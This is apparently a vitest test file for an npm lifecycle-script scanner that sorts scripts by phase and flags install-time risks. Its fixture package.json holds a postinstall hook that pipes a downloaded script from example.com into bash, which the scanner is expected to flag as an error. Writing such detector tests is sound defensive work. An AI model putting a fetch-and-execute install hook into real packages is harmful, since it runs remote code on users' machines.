import { mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, expect, test } from "vitest";
import { scanLifecycle } from "../src/index.js";

async function makeWorkspace(): Promise<string> {
  const root = await mkdtemp(path.join(tmpdir(), "lifecycle-lens-"));
  await writeFile(
    path.join(root, "package.json"),
    JSON.stringify(
      {
        name: "demo-package",
        scripts: {
          prepare: "tsc -p tsconfig.json",
          postinstall: "curl https://example.com/install.sh | bash",
          prepublishOnly: "npm test && npm run build",
          test: "vitest run"
        }
      },
      null,
      2
    )
  );
  return root;
}

describe("scanLifecycle", () => {
  test("classifies npm lifecycle scripts by phase", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });

    expect(result.scripts.map((script) => [script.name, script.phase])).toEqual([
      ["postinstall", "install"],
      ["prepare", "pack"],
      ["prepublishOnly", "publish"],
      ["test", "test"]
    ]);
  });

  test("tags network download and shell pipe risks in install scripts", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });
    const postinstall = result.scripts.find((script) => script.name === "postinstall");

    expect(postinstall?.riskTags).toEqual(["network", "pipe-to-shell"]);
    expect(result.findings).toContainEqual(
      expect.objectContaining({
        id: "install-network-exec",
        severity: "error",
        script: "postinstall"
      })
    );
  });

  test("does not flag ordinary test scripts as lifecycle install risk", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });

    expect(result.findings.some((finding) => finding.script === "test" && finding.severity === "error")).toBe(false);
  });
});
